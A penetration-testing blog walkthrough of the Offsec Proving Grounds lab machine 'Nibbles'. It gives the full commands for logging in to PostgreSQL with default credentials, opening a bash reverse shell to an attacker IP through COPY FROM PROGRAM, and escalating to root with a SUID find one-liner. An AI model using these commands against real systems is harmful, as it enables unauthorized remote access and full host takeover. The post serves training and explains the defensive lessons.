---
layout: post
title: "Offsec Proving Grounds - Nibbles Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-24
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, rce, suid, postgresql]
img: ":2025-11-24-nibbles/Pasted-image-20251124175254.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Nibbles — Proving Grounds

**IP:** 192.168.199.47
**OS:** Debian Linux
**Stack:** PostgreSQL 11.3–11.9 (exposed externally)
**Vulnerability chain:** Default credentials on internet-facing PostgreSQL → `COPY FROM PROGRAM` command execution → shell as `postgres` → SUID `find` binary → root

---

## 1. Overview

Nibbles is a deliberately straightforward Linux box. PostgreSQL is running on a non-standard port (5437) and exposed to the network with default credentials still active. PostgreSQL's `COPY FROM PROGRAM` feature lets any superuser execute OS commands — making default credentials on an externally-accessible PostgreSQL instance equivalent to unauthenticated RCE. Once inside as `postgres`, a SUID `find` binary provides a one-liner path to root.

This box is a clean demonstration of why database services should never be exposed on public interfaces with default credentials.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -sV -sC -A 192.168.199.47
```

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.3 |
| 22 | SSH | OpenSSH 7.9p1 |
| 80 | HTTP | Apache 2.4.38 |
| 5437 | PostgreSQL | 11.3–11.9 |

Port 5437 stands out immediately — PostgreSQL is not only running but listening on all interfaces rather than localhost. This is the target.

---

## 3. Vulnerability Identification

### PostgreSQL default credentials

I attempted a connection with the well-known default credential pair:

```bash
psql -h 192.168.199.47 -p 5437 -U postgres
# Password: postgres
```

Connected. The `postgres` user has superuser privileges.

### COPY FROM PROGRAM — OS command execution as superuser

PostgreSQL's `COPY FROM PROGRAM` feature allows a superuser to execute a shell command and load its output into a table. This is a documented, intentional feature — which makes it a reliable RCE primitive whenever default credentials are left in place on an exposed instance.

---

## 4. Exploitation

### Step 1 — Execute a reverse shell via COPY FROM PROGRAM

I set up a listener on my attacking machine:

```bash
nc -nlvp 4444
```

In the psql session, I created a table and used `COPY FROM PROGRAM` to execute a bash reverse shell:

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/192.168.45.X/4444 0>&1"';
```

Shell connected as `postgres`.

**Why it works:** `COPY FROM PROGRAM` was designed for legitimate ETL operations — loading data by running a shell command. PostgreSQL runs the command using the OS user that the service runs as (`postgres`), with no sandboxing. A superuser can't be prevented from using this feature; the only defense is not giving superuser access or not exposing PostgreSQL to untrusted networks. Default credentials eliminate both protections.

---

## 5. Privilege Escalation

### SUID find binary

I checked for SUID binaries:

```bash
find / -perm -u=s -type f 2>/dev/null
```

`/usr/bin/find` appeared in the output with the SUID bit set. GTFOBins documents the exact abuse path:

```bash
find . -exec /bin/sh -p \; -quit
```

```
# whoami
root
```

**Why it works:** When `find` has the SUID bit, it runs as root. The `-exec` flag executes an arbitrary command in the context of that privileged process. `/bin/sh -p` preserves the effective UID (root) in the spawned shell. This is one of the most reliable SUID escalations — `find` is a common enough binary that it occasionally ends up SUID by accident.

---

## 6. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
nibbles
root
<flag>

...inet 192.168.199.47/24...
```

---

## 7. What I Learned

**What worked:**
- Spotting PostgreSQL on port 5437 during the scan and trying default creds before anything else. It took less than a minute to get a shell.
- `COPY FROM PROGRAM` is a technique worth internalizing — it works whenever you have PostgreSQL superuser access, whether through default creds, SQLi, or credential reuse

**Key takeaway:**
PostgreSQL is commonly overlooked in initial scanning because it's "just a database." But a PostgreSQL superuser is equivalent to OS command execution — `COPY FROM PROGRAM` is built-in and requires no exploit. Any PostgreSQL instance listening on a public interface with default credentials (`postgres:postgres`) is a trivial foothold. The SUID `find` escalation is a clean one-liner once you see it in SUID output — memorize it.

---

## 8. References

- PostgreSQL `COPY FROM PROGRAM` — superuser OS command execution
- GTFOBins — `find` SUID escalation: `find . -exec /bin/sh -p \; -quit`
- vsftpd 3.0.3, Apache 2.4.38 (Debian) — enumerated but not exploited
